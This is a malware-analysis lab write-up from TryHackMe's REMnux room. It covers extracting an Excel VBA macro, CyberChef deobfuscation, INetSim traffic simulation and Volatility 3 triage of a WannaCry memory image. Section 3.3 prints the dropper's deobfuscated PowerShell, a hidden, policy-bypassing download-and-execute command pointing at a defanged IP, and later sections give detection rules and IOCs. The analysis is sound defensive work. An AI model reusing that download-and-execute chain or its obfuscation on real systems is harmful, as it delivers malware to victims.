# REMnux Malware Analysis Lab: Macro Dropper, INetSim, and WannaCry Memory Forensics

🌐 **Language:** English | [العربية](README.ar.md)

> **Disclaimer:** This writeup documents a guided lab on TryHackMe ("REMnux: Getting Started"), done in an isolated, intentionally provided environment with sample files supplied by the room. The malicious URL and IP shown are indicators of compromise from the lab sample and are **defanged** below. Do not run these techniques against systems you do not own or have written permission to test. The room flag and the room's answer key are intentionally not included.

---

## 1. Objective

Practice the first steps of a malware-analysis workflow on REMnux, a Linux distribution built for reverse engineering malware:

1. Triage a suspicious Office document and extract its VBA macro (`oledump.py`).
2. Deobfuscate the embedded PowerShell command (CyberChef).
3. Simulate internet services safely so malware behavior can be observed without real network access (INetSim).
4. Triage a Windows memory image from a WannaCry infection with Volatility 3.

## 2. Lab environment

| Item | Value |
|---|---|
| Platform | TryHackMe, in-browser AttackBox + REMnux VM |
| Analysis OS | REMnux (Ubuntu-based) |
| Samples | `agenttesla.xlsm` (Excel macro document), `Wcry_memory_image` (WannaCry memory dump, `wcry.mem`) |
| Tools | `oledump.py`, CyberChef, INetSim, `wget`, Volatility 3 (`vol3`, Framework 2.0.0), `strings` |
| Network | Isolated lab network; no real malware infrastructure contacted |

## 3. Part 1: Extracting the macro from an Excel file

### 3.1 Listing the OLE streams

I first tried `oledump` (command not found), then `oledump.py` with a typo in the file name (`.xslm` instead of `.xlsm`), which returned `Error: ... is not a file`. After checking with `ls` and fixing the name:

```bash
oledump.py agenttesla.xlsm
```

The output listed the streams inside `xl/vbaProject.bin`. Streams **A3** (`VBA/Sheet1`) and **A4** (`VBA/ThisWorkbook`) were flagged as macros, and A4 had a capital `M`, which in `oledump` output marks a stream that contains actual macro code.

![oledump stream list](images/01-oledump-streams.png)

### 3.2 Dumping and decompressing the macro stream

```bash
oledump.py agenttesla.xlsm -s 4                  # raw bytes of stream 4
oledump.py agenttesla.xlsm -s 4 --vbadecompress  # readable VBA source
```

`-s` selects one stream. The raw dump is compressed, so `--vbadecompress` was needed to read the source.

![Decompressed VBA macro](images/03-vba-macro-decompressed.png)

What the macro does, from the decompressed source:

- It runs automatically from `Private Sub Workbook_Open()`, so it fires when the workbook is opened.
- It builds a command string `Sqtnew` that is full of junk `*` and `^` characters.
- It removes them with two `Replace(...)` calls, creates a `WScript.Shell` object, and runs the cleaned string with `.Exec(...)`.

The inserted `*` and `^` characters are simple string obfuscation. They break up keywords such as `powershell` and `Invoke-WebRequest` so that basic string matching misses them.

### 3.3 Deobfuscating with CyberChef

I used two **Find / Replace** operations in CyberChef (one for `*`, one for `^`, both set to a simple string with an empty replacement) to do exactly what the macro does:

![CyberChef deobfuscation](images/02-cyberchef-deobfuscation.png)

Result:

```powershell
powershell -WindowStyle hidden -executionpolicy bypass;
$TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } -PassThru;
Invoke-WebRequest -Uri "hxxp://193[.]203[.]203[.]67/rt/Doc-3737122pdf[.]exe" -OutFile $TempFile;
Start-Process $TempFile;
```

### 3.4 Reading the PowerShell

| Part | Meaning |
|---|---|
| `-WindowStyle hidden` | Window is not shown to the user |
| `-executionpolicy bypass` | Ignores the PowerShell script execution policy for this run |
| `GetTempFileName()` + `Rename-Item ... 'tmp$' → 'exe'` | Creates a temp file and renames it to `.exe` |
| `Invoke-WebRequest -Uri ... -OutFile $TempFile` | Downloads the payload into that temp file |
| `Start-Process $TempFile` | Executes the downloaded binary |

**Chain:** open the workbook → macro runs → hidden PowerShell → download a file from a remote IP → run it. The payload name `Doc-3737122pdf.exe` is designed to look like a document.

### 3.5 A second file: `possible_malicious.docx`

The room repeats the same workflow on a Word file. Run `oledump.py` on it, count the streams it lists, and look for the stream marked with `M`. The method is identical to the Excel case; only the container (`.docx` vs `.xlsm`) changes.

## 4. Part 2: Simulating the internet with INetSim

INetSim fakes common internet services (DNS, HTTP/S, FTP, SMTP, POP3) so that malware that "phones home" can be observed safely, with every request logged.

**Room setup step:** INetSim ships with `dns_default_ip` commented out (`#dns_default_ip 0.0.0.0`). The room has you uncomment it and set it to the REMnux machine's own IP in `/etc/inetsim/inetsim.conf`, so fake DNS answers point at the simulator, then start it with `sudo inetsim`. Browsing to the REMnux IP over HTTPS from the AttackBox shows INetSim's default fake page (after accepting the certificate warning).

In my run, INetSim started with this output:

- Most services started (DNS 53, FTP 21, SMTP 25/465, POP3 110/995, FTPS 990, HTTPS 443).
- `http_80_tcp` **failed**, and INetSim warned that a UDP socket was "already in use".
- Because HTTPS on 443 was running, I used it for the test.

![INetSim started, http_80 failed](images/04-inetsim-started.png)

To mimic malware downloading a second-stage file, I requested files from the fake server with `wget` (a script-like file and a plain text file). INetSim uses a self-signed certificate (CN `inetsim.org`), so `wget` needs `--no-check-certificate`:

```bash
sudo wget https://<REMNUX_IP>/second_payload.ps1 --no-check-certificate
```

### 4.1 Reading the INetSim report

Reading the report as the normal user gave `Permission denied`, so I switched to root with `sudo -i`:

```bash
cat /var/log/inetsim/report/report.<SESSION_ID>.txt
```

The report logged every request with timestamp, protocol, method (`GET`), requested URL, and the fake file INetSim served from `/var/lib/inetsim/http/fakefiles/`. That is the same kind of evidence a real analyst would use to see what a sample tried to download.

![INetSim report](images/05-inetsim-report.png)

## 5. Part 3: Memory forensics with Volatility 3

The room supplied a memory image from a WannaCry-infected Windows machine. I ran Volatility 3 against it (`vol3 -f wcry.mem <plugin>`). Plugins covered in the room:

| Plugin | Purpose |
|---|---|
| `windows.pslist.PsList` | List active processes |
| `windows.pstree.PsTree` | Processes as a parent/child tree |
| `windows.psscan.PsScan` | Scan memory for process structures, including hidden or terminated ones |
| `windows.cmdline.CmdLine` | Command line of each process |
| `windows.filescan.FileScan` | File objects found in memory |
| `windows.dlllist.DllList` | DLLs loaded by each process |
| `windows.malfind.Malfind` | Memory regions that look like injected code |

### 5.1 Process tree

In the `PsTree` output, `@WanaDecryptor@.exe` (PID 740) appeared as a child of `tasksche.exe` (PID 1940), which was a child of `explorer.exe` (PID 1636). An unexpected process hierarchy like this is exactly the kind of thing a tree view makes visible.

### 5.2 Malfind

```bash
vol3 -f wcry.mem windows.malfind.Malfind
```

`Malfind` looks for memory regions with suspicious protections (for example `PAGE_EXECUTE_READWRITE` and no backing file). In my output, `csrss.exe` (a normal Windows system process) had such a region, and the output included a hex dump and disassembly of the region.

![PsTree and Malfind](images/06-volatility-pstree-malfind.png)

### 5.3 DLL list

```bash
vol3 -f wcry.mem windows.dlllist.DllList
```

The `DllList` output showed the DLLs loaded by `@WanaDecryptor@.exe`, and the executable's own path on disk, a randomly named folder under `C:\Intel\`. A system binary running from a random folder outside `System32` is a strong red flag.

![DllList](images/07-volatility-dlllist.png)

### 5.4 Preprocessing evidence in bulk

A common forensic practice is to run tools once and save the output as text so other analysts can search it quickly. The room shows two ways:

```bash
# run every plugin and save each result to its own text file (-q = quiet, no progress bar)
for plugin in windows.malfind.Malfind windows.psscan.PsScan windows.pstree.PsTree \
              windows.pslist.PsList windows.cmdline.CmdLine windows.filescan.FileScan \
              windows.dlllist.DllList; do
  vol3 -q -f wcry.mem $plugin > wcry.$plugin.txt
done

# extract three kinds of strings from the same memory image
strings wcry.mem        > wcry.strings.ascii.txt
strings -e l wcry.mem   > wcry.strings.unicode_little_endian.txt
strings -e b wcry.mem   > wcry.strings.unicode_big_endian.txt
```

`strings` finds ASCII by default; `-e l` and `-e b` extract 16-bit little-endian and big-endian text. Windows often stores text as 16-bit, so all three are worth running.

## 6. Key takeaways

1. Office macros are still a common delivery method. Check streams with `oledump.py`; a capital `M` marks streams with real macro code.
2. Simple obfuscation (`*`, `^` inserted into strings) is trivial to remove once you see what the script itself does. Reproducing its `Replace` logic in CyberChef is faster than guessing.
3. The behavior chain matters more than any single string: macro auto-run → hidden PowerShell with execution policy bypass → download to a temp file → rename to `.exe` → execute.
4. INetSim lets you see what malware requests without giving it real internet access, and its report is useful evidence.
5. Save tool output to files (a `for` loop over plugins, plus `strings`) so evidence is searchable before the deep analysis starts.
6. In memory forensics, compare views: `PsTree`/`PsList` for hierarchy, `Malfind` for injection, `DllList` for paths and loaded modules.

## 7. Defensive recommendations

- **Block or restrict macros** from the internet (Mark-of-the-Web policy) and only allow signed macros.
- **Detect Office spawning scripting engines.** Alert when `EXCEL.EXE` or `WINWORD.EXE` launches `wscript.exe`, `cscript.exe`, or `powershell.exe`.
- **Detect risky PowerShell flags**, such as `-WindowStyle hidden` combined with `-executionpolicy bypass`, plus `Invoke-WebRequest` to a raw IP address.
- **Watch for executables written to temp folders** and then launched.
- **Block the IOCs** at the proxy/DNS/firewall and hunt for them in logs.
- **Collect memory** early in an incident. Processes, injected code, and loaded modules can disappear after a reboot.

### MITRE ATT&CK mapping (for the macro chain)

| Technique | ID |
|---|---|
| User Execution: Malicious File | T1204.002 |
| Command and Scripting Interpreter: Visual Basic | T1059.005 |
| Command and Scripting Interpreter: PowerShell | T1059.001 |
| Obfuscated Files or Information | T1027 |
| Ingress Tool Transfer | T1105 |

## 8. Indicators (defanged)

| Type | Value |
|---|---|
| URL | `hxxp://193[.]203[.]203[.]67/rt/Doc-3737122pdf[.]exe` |
| IP | `193[.]203[.]203[.]67` |
| File name | `Doc-3737122pdf.exe` |

## 9. What I left out

The room flag, the room's question answers, and the machine IPs assigned to my session. Screenshots were cropped to the terminal output.
